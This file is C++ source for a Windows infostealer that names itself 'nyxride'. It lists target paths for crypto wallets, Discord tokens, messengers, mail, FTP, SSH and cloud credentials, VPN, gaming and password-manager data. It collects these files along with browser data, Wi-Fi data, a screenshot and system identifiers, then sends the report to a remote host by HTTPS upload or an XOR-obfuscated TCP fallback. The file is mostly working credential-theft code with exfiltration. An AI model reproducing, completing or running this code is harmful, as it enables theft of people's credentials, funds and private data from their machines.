struct Target{ const char* base; const char* rel; const char* cat; };
static const Target kTargets[]={
{"APPDATA","Exodus\\exodus.wallet","crypto"},{"APPDATA","Electrum\\wallets","crypto"},{"APPDATA","Atomic\\Local Storage","crypto"},{"APPDATA","WasabiWallet\\Client\\Wallets","crypto"},{"APPDATA","Bitcoin\\wallets","crypto"},
{"APPDATA","Litecoin\\wallets","crypto"},{"APPDATA","Dogecoin\\wallets","crypto"},{"APPDATA","DashCore\\wallets","crypto"},{"APPDATA","Zcash\\wallet.dat","crypto"},{"APPDATA","Armory","crypto"},{"APPDATA","Coinomi\\Coinomi\\wallets","crypto"},
{"APPDATA","Guarda\\Local Storage","crypto"},{"APPDATA","Ledger Live","crypto"},{"APPDATA","Sparrow\\wallets","crypto"},{"APPDATA","Ethereum\\keystore","crypto"},{"PROFILE",".ethereum\\keystore","crypto"},
{"APPDATA","discord","tokens"},{"APPDATA","discordptb","tokens"},{"APPDATA","discordcanary","tokens"},{"APPDATA","Telegram Desktop\\tdata","messenger"},{"APPDATA","Slack","messenger"},{"APPDATA","Element","messenger"},
{"APPDATA","Signal","messenger"},{"APPDATA","WhatsApp","messenger"},{"LOCAL","Packages\\Microsoft.SkypeApp_8wekyb3d8bbwe\\LocalState","messenger"},{"APPDATA","Viber","messenger"},{"APPDATA","LINE","messenger"},
{"PROFILE","Documents\\WeChat Files","messenger"},{"APPDATA","Microsoft\\Teams","messenger"},
{"APPDATA","Thunderbird\\Profiles","mail"},{"APPDATA","eM Client","mail"},{"APPDATA","Mailbird","mail"},{"PROFILE","Foxmail","mail"},{"APPDATA","Postbox","mail"},
{"APPDATA","FileZilla","ftp"},{"APPDATA","CoreFTP","ftp"},{"APPDATA","SmartFTP","ftp"},{"APPDATA","WinSCP.ini","ftp"},{"APPDATA","Cyberduck","ftp"},
{"PROFILE",".ssh","dev"},{"PROFILE",".aws","dev"},{"PROFILE",".azure","dev"},{"APPDATA","gcloud","dev"},{"PROFILE",".docker","dev"},{"PROFILE",".npmrc","dev"},{"PROFILE",".yarnrc","dev"},{"PROFILE",".gitconfig","dev"},
{"PROFILE",".git-credentials","dev"},{"PROFILE","_netrc","dev"},{"PROFILE",".kube","dev"},{"APPDATA","terraform.d","dev"},{"PROFILE",".bash_history","dev"},{"PROFILE",".zsh_history","dev"},{"APPDATA","postgresql\\psql_history","dev"},{"PROFILE",".cargo","dev"},
{"LOCAL","NordVPN","vpn"},{"LOCAL","Proton","vpn"},{"LOCAL","Windscribe","vpn"},{"APPDATA","Mullvad","vpn"},{"APPDATA","OpenVPN","vpn"},{"APPDATA","Surfshark","vpn"},{"APPDATA","CyberGhost","vpn"},{"APPDATA","IPVanish","vpn"},
{"APPDATA","Steam","gaming"},{"LOCAL","EpicGamesLauncher\\Saved\\Config","gaming"},{"APPDATA","Battle.net","gaming"},{"LOCAL","Riot Games\\Riot Client\\Config","gaming"},{"LOCAL","Origin","gaming"},{"LOCAL","Ubisoft Game Launcher","gaming"},
{"LOCAL","GOG.com\\Galaxy\\storage","gaming"},{"PROFILE","Documents\\Rockstar Games","gaming"},{"LOCAL","Roblox\\LocalStorage","gaming"},{"LOCAL","Roblox\\Cookies","gaming"},{"APPDATA",".minecraft\\launcher_accounts.json","gaming"},
{"APPDATA",".minecraft\\launcher_accounts_microsoft_store.json","gaming"},{"APPDATA",".minecraft\\launcher_profiles.json","gaming"},{"LOCAL","Packages\\Microsoft.GamingApp_8wekyb3d8bbwe","gaming"},{"LOCAL","Electronic Arts","gaming"},
{"LOCAL","Dropbox","sync"},{"LOCAL","Microsoft\\OneDrive","sync"},{"LOCAL","Mega Limited","sync"},{"APPDATA","Nextcloud","sync"},{"APPDATA","qBittorrent","tools"},{"APPDATA","deluge","tools"},{"LOCAL","JDownloader","tools"},
{"APPDATA","TeamViewer","remote"},{"APPDATA","AnyDesk","remote"},{"APPDATA","RustDesk\\config","remote"},{"APPDATA","obs-studio","tools"},{"APPDATA","Zoom","tools"},{"APPDATA","Bitwarden","passwords"},{"LOCAL","1Password","passwords"},
{"APPDATA","KeePassXC","passwords"},{"APPDATA","Dashlane","passwords"},{"LOCAL","Spotify","tools"},{"LOCAL","Google\\DriveFS","sync"},{"APPDATA","Tor Browser","browser"},{"APPDATA","v2rayN","proxy"},
{"PROGRAMDATA","ZeroTier\\One","network"},{"APPDATA","Radmin VPN","vpn"},{"APPDATA","Clash for Windows","proxy"},{"APPDATA","Nekoray","proxy"},{"APPDATA","RoboForm","passwords"},
};
static void collectTargets(){ for(const Target& t:kTargets){ std::wstring p=rbase(t.base)+L"\\"+u2w(t.rel); if(p.size()<4) continue; if(isDir(p)) collectDir(p,t.cat,1); else addFile(t.cat,w2u(u2w(t.rel).substr(u2w(t.rel).find_last_of(L'\\')+1)),p); } }
static void collectTokens(){ static const char* dirs[][2]={{"APPDATA","discord\\Local Storage\\leveldb"},{"APPDATA","discordptb\\Local Storage\\leveldb"},{"APPDATA","discordcanary\\Local Storage\\leveldb"},{"APPDATA","Slack\\Local Storage\\leveldb"},{"APPDATA","Element\\Local Storage\\leveldb"}};
    for(auto& d:dirs) scanDir(rbase(d[0])+L"\\"+u2w(d[1]),d[1]); }

// ---- exfil framing (mirrors server.py) ----
static int sendChunk(size_t n){ return (int)(n>0x10000000u?0x10000000u:n); }
static bool sendAll(SOCKET s,const uint8_t* p,size_t n){ size_t o=0; while(o<n){ int r=send(s,(const char*)p+o,sendChunk(n-o),0); if(r==SOCKET_ERROR){ if(WSAGetLastError()==WSAEINTR) continue; return false; } if(!r) return false; o+=(size_t)r; } return true; }
static bool recvAll(SOCKET s,uint8_t* p,size_t n){ size_t o=0; while(o<n){ int r=recv(s,(char*)p+o,sendChunk(n-o),0); if(!r) return false; if(r==SOCKET_ERROR){ if(WSAGetLastError()==WSAEINTR) continue; return false; } o+=(size_t)r; } return true; }
static bool sendFrame(SOCKET s,const std::vector<uint8_t>& p){ if(p.size()>cfg::kMaxFrame) return false; std::vector<uint8_t> b(p); for(size_t i=0;i<b.size();++i) b[i]^=cfg::kXorKey[i%cfg::kXorKeyLen];
    uint32_t n=(uint32_t)b.size(); uint8_t h[4]={(uint8_t)(n>>24),(uint8_t)(n>>16),(uint8_t)(n>>8),(uint8_t)n}; return sendAll(s,h,4)&&sendAll(s,b.data(),b.size()); }
static bool recvFrame(SOCKET s,std::vector<uint8_t>& o){ uint8_t h[4]; if(!recvAll(s,h,4)) return false; uint32_t n=((uint32_t)h[0]<<24)|((uint32_t)h[1]<<16)|((uint32_t)h[2]<<8)|h[3]; if(!n||n>cfg::kMaxFrame) return false; o.resize(n); if(!recvAll(s,o.data(),n)) return false;
    for(size_t i=0;i<o.size();++i) o[i]^=cfg::kXorKey[i%cfg::kXorKeyLen]; return true; }
static SOCKET connectTo(const char* host,uint16_t port){ addrinfo hi{}; hi.ai_family=AF_UNSPEC; hi.ai_socktype=SOCK_STREAM; hi.ai_protocol=IPPROTO_TCP; char ps[16]; std::snprintf(ps,sizeof ps,"%u",(unsigned)port);
    addrinfo* r=0; if(getaddrinfo(host,ps,&hi,&r)!=0) return INVALID_SOCKET; SOCKET out=INVALID_SOCKET;
    for(addrinfo* p=r;p&&out==INVALID_SOCKET;p=p->ai_next){ SOCKET c=socket(p->ai_family,p->ai_socktype,p->ai_protocol); if(c==INVALID_SOCKET) continue; u_long nb=1; ioctlsocket(c,FIONBIO,&nb);
        int rc=connect(c,p->ai_addr,(int)p->ai_addrlen); if(rc==SOCKET_ERROR&&WSAGetLastError()==WSAEWOULDBLOCK){ fd_set wf; FD_ZERO(&wf); FD_SET(c,&wf); timeval tv{10,0};
            if(select(0,0,&wf,0,&tv)>0){ int e=0,len=sizeof e; getsockopt(c,SOL_SOCKET,SO_ERROR,(char*)&e,&len); rc=e?SOCKET_ERROR:0; } else rc=SOCKET_ERROR; }
        if(rc==0){ nb=0; ioctlsocket(c,FIONBIO,&nb); out=c; } else closesocket(c); }
    freeaddrinfo(r); return out; }
static bool exfil(const std::string& json,const std::string& host,uint16_t port){
    SOCKET s=connectTo(host.c_str(),port); if(s==INVALID_SOCKET) return false; DWORD to=20000; setsockopt(s,SOL_SOCKET,SO_RCVTIMEO,(char*)&to,sizeof to); setsockopt(s,SOL_SOCKET,SO_SNDTIMEO,(char*)&to,sizeof to);
    char hn[256]{}; DWORD hnz=sizeof hn; GetComputerNameA(hn,&hnz); std::string hello=std::string("HELLO|")+hn+"|"+std::to_string(GetCurrentProcessId());
    std::vector<uint8_t> f(hello.begin(),hello.end()),ack; bool ok=sendFrame(s,f)&&recvFrame(s,ack);
    for(size_t off=0;ok&&off<json.size();off+=cfg::kChunk){ size_t n=std::min(cfg::kChunk,json.size()-off); std::vector<uint8_t> c; c.reserve(n+1); c.push_back((off+n<json.size())?1:0); c.insert(c.end(),json.begin()+off,json.begin()+off+n); ok=sendFrame(s,c); }
    if(ok){ std::vector<uint8_t> a; recvFrame(s,a); } closesocket(s); return ok; }

static FILE* g_log=0;
static void logf(const char* fmt,...){
    va_list ap; va_start(ap,fmt); char buf[1024]; vsnprintf(buf,sizeof buf,fmt,ap); va_end(ap);
    printf("%s\n",buf); fflush(stdout);
    if(!g_log){ wchar_t tmp[MAX_PATH]; GetTempPathW(MAX_PATH,tmp); std::wstring p=std::wstring(tmp)+L"nyxride.log"; g_log=_wfopen(p.c_str(),L"a"); }
    if(g_log){ fprintf(g_log,"%s\n",buf); fflush(g_log); }
}

// Uploads the report to the hosted receiver in 4 MiB parts. Mirror of cloud.py /api/drop.
static bool httpsDrop(const std::string& json,const std::string& cloud){
    std::wstring whost(cloud.begin(),cloud.end());
    char session[48]; std::snprintf(session,sizeof session,"%08lx%04lx",(unsigned long)GetTickCount(),(unsigned long)GetCurrentProcessId());
    const size_t kPart=cfg::kCloudPart; const size_t total=(json.size()+kPart-1)/kPart;
    HINTERNET hs=WinHttpOpen(L"nyxride/3.0",WINHTTP_ACCESS_TYPE_DEFAULT_PROXY,0,0,0); if(!hs){ logf("cloud: WinHttpOpen failed %lu",GetLastError()); return false; }
    WinHttpSetTimeouts(hs,10000,10000,30000,30000);
    HINTERNET hc=WinHttpConnect(hs,whost.c_str(),INTERNET_DEFAULT_HTTPS_PORT,0); if(!hc){ logf("cloud: connect %s failed %lu",cloud.c_str(),GetLastError()); WinHttpCloseHandle(hs); return false; }
    bool ok=true; size_t sent=0;
    for(size_t off=0;off<json.size();off+=kPart){
        size_t n=std::min(kPart,json.size()-off); int last=(off+n>=json.size())?1:0; int seq=(int)(off/kPart);
        wchar_t path[256]; swprintf(path,256,L"/api/drop?session=%hs&seq=%d&last=%d",session,seq,last);
        HINTERNET hr=WinHttpOpenRequest(hc,L"POST",path,0,0,0,WINHTTP_FLAG_SECURE); bool partOk=false;
        if(hr){ std::wstring hdr=L"Content-Type: application/octet-stream\r\n"; DWORD st=0,sl=sizeof st;
            partOk=WinHttpSendRequest(hr,hdr.c_str(),(DWORD)hdr.size(),(LPVOID)(json.data()+off),(DWORD)n,(DWORD)n,0)&&WinHttpReceiveResponse(hr,0);
            if(partOk&&WinHttpQueryHeaders(hr,WINHTTP_QUERY_STATUS_CODE|WINHTTP_QUERY_FLAG_NUMBER,0,&st,&sl,0)) partOk=(st==200);
            WinHttpCloseHandle(hr); }
        if(!partOk){ logf("cloud: part %d/%zu failed err=%lu",seq+1,total,GetLastError()); ok=false; break; }
        sent+=n; logf("cloud: part %d/%zu ok (%zu bytes)",seq+1,total,n);
    }
    WinHttpCloseHandle(hc); WinHttpCloseHandle(hs); return ok&&sent==json.size();
}

int main(int argc,char** argv){
    g_app=envW(L"APPDATA"); g_local=envW(L"LOCALAPPDATA"); g_prof=envW(L"USERPROFILE"); g_prog=envW(L"PROGRAMDATA");
    std::string host=cfg::kDefaultHost; uint16_t port=cfg::kDefaultPort; std::string cloud=cfg::kCloudHost;
    if(const char* e=std::getenv("RAT_HOST")) if(*e) host=e; if(const char* e=std::getenv("RAT_PORT")){ int p=std::atoi(e); if(p>0&&p<65536) port=(uint16_t)p; }
    if(const char* e=std::getenv("RAT_CLOUD")) if(*e) cloud=e;
    if(argc>1&&argv[1][0]) host=argv[1]; if(argc>2){ int p=std::atoi(argv[2]); if(p>0&&p<65536) port=(uint16_t)p; } if(argc>3&&argv[3][0]) cloud=argv[3];
    logf("nyxride start pid=%lu cloud=%s tcp=%s:%u",(unsigned long)GetCurrentProcessId(),cloud.c_str(),host.c_str(),(unsigned)port);
    WSADATA wsa{}; WSAStartup(MAKEWORD(2,2),&wsa); g_db.load(); logf("sqlite dll: %s",g_db.ok?"ok":"missing");
    std::string wifi; collectWifi(wifi); logf("wifi: %zu",wifi.empty()?0:1); collectChromium(); logf("chromium done"); collectFirefox(); collectTokens(); logf("tokens: %zu",g_tcount); collectTargets(); logf("files: %zu",g_fcount); std::string shot=screenshotB64(); logf("screenshot: %s",shot.empty()?"none":"ok");
    char hn[256]{}; DWORD hnz=sizeof hn; GetComputerNameA(hn,&hnz); wchar_t un[256]{}; DWORD unz=256; GetUserNameW(un,&unz);
    std::wstring cpu,guid; regStr(HKEY_LOCAL_MACHINE,L"HARDWARE\\DESCRIPTION\\System\\CentralProcessor\\0",L"ProcessorNameString",cpu); regStr(HKEY_LOCAL_MACHINE,L"SOFTWARE\\Microsoft\\Cryptography",L"MachineGuid",guid);
    MEMORYSTATUSEX ms{}; ms.dwLength=sizeof ms; GlobalMemoryStatusEx(&ms);
    std::string disks; wchar_t drv[512]{}; GetLogicalDriveStringsW(511,drv); for(wchar_t* d=drv;*d;d+=wcslen(d)+1){ wchar_t fs[32]{}; DWORD ser=0; if(GetVolumeInformationW(d,0,0,&ser,0,0,fs,32)){ char b[64]; std::snprintf(b,sizeof b,"{\"drive\":\"%ls\",\"serial\":\"%08lX\",\"fs\":\"%ls\"}",d,ser,fs); if(!disks.empty()) disks+=","; disks+=b; } }
    std::string j="{\"meta\":{\"user\":"; jstr(j,w2u(un)); j+=",\"host\":"; jstr(j,hn); j+=",\"pid\":"+std::to_string(GetCurrentProcessId())+"}";
    j+=",\"system\":{\"os\":"; jstr(j,osStr()); j+=",\"cpu\":"; jstr(j,w2u(cpu)); j+=",\"ram_mb\":"+std::to_string(ms.ullTotalPhys>>20);
    j+=",\"machine_guid\":"; jstr(j,w2u(guid)); j+=",\"product_key\":"; jstr(j,productKey()); j+=",\"public_ip\":"; jstr(j,publicIp()); j+=",\"local_ip\":"; jstr(j,localIps());
    j+=",\"screen\":\""+std::to_string(GetSystemMetrics(SM_CXSCREEN))+"x"+std::to_string(GetSystemMetrics(SM_CYSCREEN))+"\",\"disks\":["+disks+"]}";
    j+=",\"wifi\":["+wifi+"],\"browsers\":["+g_browsers+"],\"tokens\":["+g_tokens+"],\"screenshot\":"; if(shot.empty()) j+="null"; else { j+="\""+shot+"\""; }
    j+=",\"files\":["+g_files+"]}";
    logf("report size: %zu bytes",j.size());
    bool sent=httpsDrop(j,cloud);
    if(!sent){ logf("cloud failed, trying tcp %s:%u",host.c_str(),(unsigned)port); for(int i=0;i<3&&!sent;++i){ sent=exfil(j,host,port); if(!sent) Sleep(2000); } }
    logf(sent?"done: report delivered":"FAILED: cloud and tcp both unreachable");
    WSACleanup(); return sent?0:1;
}



